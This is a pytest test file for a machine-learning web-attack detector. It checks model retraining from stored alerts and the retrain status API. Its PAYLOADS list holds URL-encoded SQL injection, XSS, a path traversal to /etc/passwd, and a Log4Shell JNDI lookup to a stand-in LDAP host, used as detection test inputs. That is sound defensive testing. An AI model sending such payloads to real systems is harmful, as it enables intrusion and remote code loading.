"""
©AngelaMos | 2026
test_retrain.py

Tests POST /models/retrain from stored events to new models

The database is filled the way it fills in production, by the
real pipeline and dispatcher, so it holds attacks and nothing
else. A retrain from it has to work, and the models it leaves
behind must not take ordinary requests from the same clients
and the same hour for attacks. Also checks what /models/status
says about a running, a finished, a failed, and a rejected
retrain, that only one runs at a time, and that the API
answers from the first moment of a retrain on

Connects to:
  api/models_api         - POST /models/retrain, GET
                            /models/status
  core/alerts/dispatcher - AlertDispatcher
  core/detection         - InferenceEngine, RuleEngine
"""

import asyncio
import random
import sys
import threading
from datetime import UTC, datetime, timedelta
from importlib.abc import Loader, MetaPathFinder
from importlib.machinery import ModuleSpec
from pathlib import Path
from types import ModuleType
from unittest import mock

import fakeredis.aioredis
import numpy as np
import pytest
import torch
from httpx import AsyncClient
from sqlalchemy.ext.asyncio import AsyncEngine, AsyncSession, async_sessionmaker

from app.config import settings
from app.core.alerts.dispatcher import AlertDispatcher
from app.core.detection.ensemble import classify_severity
from app.core.detection.inference import InferenceEngine
from app.core.detection.rules import RuleEngine
from app.core.ingestion.pipeline import Pipeline, ScoredRequest
from ml import orchestrator as orchestrator_module
from ml import synthetic as synthetic_module
from ml.metadata import save_model_metadata
from ml.orchestrator import TrainingOrchestrator


TUESDAY = datetime(2026, 12, 22, 9, tzinfo = UTC)
CLIENTS = ["172.20.0.1", "198.51.100.20", "203.0.113.7", "203.0.113.8"]
BROWSER = "Mozilla/5.0 (X11; Linux x86_64; rv:134.0) Gecko/20100101 Firefox/134.0"
ATTACKS = 250
VISITS = 600

PAYLOADS = [
    "/login?user=admin%27%20OR%201%3D1--",
    "/search?q=%3Cscript%3Ealert(1)%3C%2Fscript%3E",
    "/static/..%2F..%2F..%2Fetc%2Fpasswd",
    "/?x=%24%7Bjndi%3Aldap%3A%2F%2F198.51.100.66%2Fa%7D",
]
PAGES = [
    "/",
    "/index.html",
    "/search?q=winter+jackets",
    "/products/42",
    "/login",
    "/assets/app.css",
]


def _lines(uris: list[str], count: int, start: datetime) -> list[str]:
    """
    Requests of a few clients, spread over the hour after start
    """
    lines = []
    for i in range(count):
        moment = start + timedelta(seconds = i * 3600 // count)
        lines.append(
            f"{CLIENTS[i % len(CLIENTS)]} - - [{moment:%d/%b/%Y:%H:%M:%S %z}] "
            f'"GET {uris[i % len(uris)]} HTTP/1.1" 200 {900 + 700 * (i % 9)} '
            f'"-" "{BROWSER}"'
        )
    return lines


async def _watch(
    lines: list[str],
    db_engine: AsyncEngine,
    models: InferenceEngine | None = None,
) -> list[ScoredRequest]:
    """
    Score log lines and store what alerts, like the running backend
    """
    redis = fakeredis.aioredis.FakeRedis(decode_responses = True)
    sessions = async_sessionmaker(db_engine, class_ = AsyncSession)
    dispatcher = AlertDispatcher(redis, sessions)
    results: list[ScoredRequest] = []

    async def dispatch(scored: ScoredRequest) -> None:
        """
        Keep a result, and pass it on to the dispatcher
        """
        results.append(scored)
        await dispatcher.dispatch(scored)

    pipeline = Pipeline(
        redis_client = redis,
        rule_engine = RuleEngine(),
        inference_engine = models,
        on_result = dispatch,
    )
    await pipeline.start()
    for line in lines:
        await pipeline.raw_queue.put(line)
    await pipeline.stop()
    await dispatcher.stop()
    return results


def _severities(results: list[ScoredRequest]) -> set[str]:
    """
    Every severity that occurs in the results
    """
    return {classify_severity(scored.final_score) for scored in results}


@pytest.fixture(autouse = True)
def fixed_seed() -> None:
    """
    Make the random choices of the generators and of the training the same in
    every run. The times of the generated requests still count back from now
    """
    random.seed(7)
    np.random.seed(7)
    torch.manual_seed(7)


@pytest.fixture
def model_dir(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> Path:
    """
    Empty directory the retrain writes its models to
    """
    path = tmp_path / "models"
    monkeypatch.setattr(settings, "model_dir", str(path))
    return path


@pytest.mark.usefixtures("isolated_mlflow")
async def test_models_retrained_from_attacks_leave_visitors_alone(
    db_client: AsyncClient,
    db_engine: AsyncEngine,
    model_dir: Path,
) -> None:
    """
    A database that holds only attacks is enough for a retrain, and does not
    teach the models that everything these clients send is one
    """
    await _watch(_lines(PAYLOADS, ATTACKS, TUESDAY), db_engine)

    response = await db_client.post("/models/retrain")
    assert response.status_code == 202

    status = (await db_client.get("/models/status")).json()
    assert status["last_retrain"] == {
        "job_id": response.json()["job_id"],
        "state": "succeeded",
        "passed_gates": True,
        "error": None,
    }
    active = status["active_models"]
    assert [model["model_type"] for model in active] == [
        "ensemble",
        "autoencoder",
        "isolation_forest",
        "random_forest",
    ]
    assert all(model["training_samples"] > ATTACKS for model in active)
    assert all(0 <= model["metrics"]["f1"] <= 1 for model in active)
    assert [model["threshold"] is None for model in active] == [True, False, True, True]

    models = InferenceEngine(str(model_dir))
    visits = await _watch(_lines(PAGES, VISITS, TUESDAY), db_engine, models)
    assert len(visits) == VISITS
    assert _severities(visits) == {"LOW"}
    attacks = await _watch(_lines(PAYLOADS, len(PAYLOADS), TUESDAY), db_engine, models)
    assert _severities(attacks) == {"HIGH"}


@pytest.mark.usefixtures("model_dir")
async def test_one_retrain_at_a_time(
    db_client: AsyncClient,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """
    A second request is refused from the moment the first was accepted
    """
    training = threading.Event()
    finish = threading.Event()

    def wait(*_args: object) -> None:
        """
        Stand in for a training that goes on until the test ends it
        """
        training.set()
        finish.wait(timeout = 30)
        raise RuntimeError("stopped by the test")

    monkeypatch.setattr(TrainingOrchestrator, "run", wait)

    first = asyncio.create_task(db_client.post("/models/retrain"))
    try:
        await asyncio.to_thread(training.wait, 30)
        status = (await db_client.get("/models/status")).json()
        second = await db_client.post("/models/retrain")
    finally:
        finish.set()
    accepted = await first

    assert accepted.status_code == 202
    assert status["last_retrain"]["state"] == "running"
    assert status["last_retrain"]["job_id"] == accepted.json()["job_id"]
    assert second.status_code == 409


class HeldUpImport(MetaPathFinder, Loader):
    """
    Lets an import begin, waits until the test releases it, and has it fail
    """
    def __init__(self, module: str) -> None:
        self._module = module
        self.has_begun = threading.Event()
        self.release = threading.Event()
        self.was_released = False

    def find_spec(
        self,
        fullname: str,
        path: object,
        target: object = None,
    ) -> ModuleSpec | None:
        """
        Offer to load this module, and leave the others to Python
        """
        return ModuleSpec(fullname, self) if fullname == self._module else None

    def exec_module(self, module: ModuleType) -> None:
        """
        Take as long as the code of a large library
        """
        self.has_begun.set()
        self.was_released = self.release.wait(timeout = 10)
        raise ImportError("stopped by the test")


@pytest.mark.usefixtures("model_dir")
async def test_api_answers_while_the_training_code_is_loading(
    db_client: AsyncClient,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """
    That takes seconds in the first retrain of a process, for which neither
    the pages nor the live alerts can wait
    """
    loading = HeldUpImport("ml.orchestrator")
    monkeypatch.setattr(sys, "meta_path", [loading, *sys.meta_path])
    monkeypatch.delitem(sys.modules, "ml.orchestrator")

    retrain = asyncio.create_task(db_client.post("/models/retrain"))
    await asyncio.to_thread(loading.has_begun.wait, 30)
    health = await db_client.get("/health")
    loading.release.set()
    await retrain

    assert health.status_code == 200
    assert loading.was_released


async def test_failed_retrain_is_reported(
    db_client: AsyncClient,
    model_dir: Path,
) -> None:
    """
    The reason of a failure is in the status, and a new attempt is possible
    """
    model_dir.write_text("not a directory")
    first = await db_client.post("/models/retrain")
    assert first.status_code == 202

    last_retrain = (await db_client.get("/models/status")).json()["last_retrain"]
    assert last_retrain["state"] == "failed"
    assert last_retrain["error"].startswith("FileExistsError")
    assert last_retrain["passed_gates"] is None

    second = await db_client.post("/models/retrain")
    assert second.status_code == 202
    assert second.json()["job_id"] != first.json()["job_id"]


@pytest.mark.usefixtures("isolated_mlflow")
async def test_retrain_without_a_verdict_has_failed(
    db_client: AsyncClient,
    db_session: AsyncSession,
    model_dir: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """
    A validation that cannot run says nothing about the new models. The status
    has the reason, and still shows the models in use
    """
    model_dir.mkdir()
    for name in ("ae.onnx", "rf.onnx", "if.onnx"):
        (model_dir / name).write_bytes(b"in use")
    await save_model_metadata(db_session, model_dir, training_samples = 100)
    before = (await db_client.get("/models/status")).json()["active_models"]
    assert len(before) == 4

    monkeypatch.setattr(synthetic_module, "BASELINE_NORMAL", 120)
    monkeypatch.setattr(synthetic_module, "BASELINE_ATTACK", 60)
    broken = mock.Mock(side_effect = RuntimeError("no memory left"))
    monkeypatch.setattr(orchestrator_module, "validate_ensemble", broken)
    assert (await db_client.post("/models/retrain")).status_code == 202

    status = (await db_client.get("/models/status")).json()
    assert status["last_retrain"]["state"] == "failed"
    assert status["last_retrain"]["passed_gates"] is None
    assert status["last_retrain"]["error"] == "RuntimeError: no memory left"
    assert status["active_models"] == before
    assert {path.read_bytes() for path in model_dir.iterdir()} == {b"in use"}


@pytest.mark.usefixtures("model_dir")
async def test_status_says_that_models_without_a_record_are_in_place(
    db_client: AsyncClient,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """
    New models that passed the gates replace the old ones before the database
    hears of them. If that fails, the old ones are not in use any more
    """
    passed = mock.Mock(passed_gates = True, ae_metrics = {"ae_threshold": 0.5})
    monkeypatch.setattr(TrainingOrchestrator, "run", lambda *_args: passed)
    refusal = mock.AsyncMock(side_effect = ValueError("value out of range"))
    monkeypatch.setattr("ml.metadata.save_model_metadata", refusal)

    assert (await db_client.post("/models/retrain")).status_code == 202

    last_retrain = (await db_client.get("/models/status")).json()["last_retrain"]
    assert last_retrain["state"] == "failed"
    assert "new models are in place" in last_retrain["error"]
    assert "value out of range" in last_retrain["error"]


@pytest.mark.usefixtures("model_dir")
async def test_rejected_models_are_not_shown_as_active(
    db_client: AsyncClient,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """
    A retrain whose models fail the quality gates changes nothing but the
    status of the last retrain
    """
    rejected = mock.Mock(passed_gates = False)
    monkeypatch.setattr(TrainingOrchestrator, "run", lambda *_args: rejected)

    response = await db_client.post("/models/retrain")
    assert response.status_code == 202

    status = (await db_client.get("/models/status")).json()
    assert status["last_retrain"]["state"] == "succeeded"
    assert status["last_retrain"]["passed_gates"] is False
    assert status["active_models"] == []


async def test_status_without_a_retrain(db_client: AsyncClient) -> None:
    """
    Nothing is reported before the first retrain
    """
    response = await db_client.get("/models/status")
    assert response.json()["last_retrain"] is None
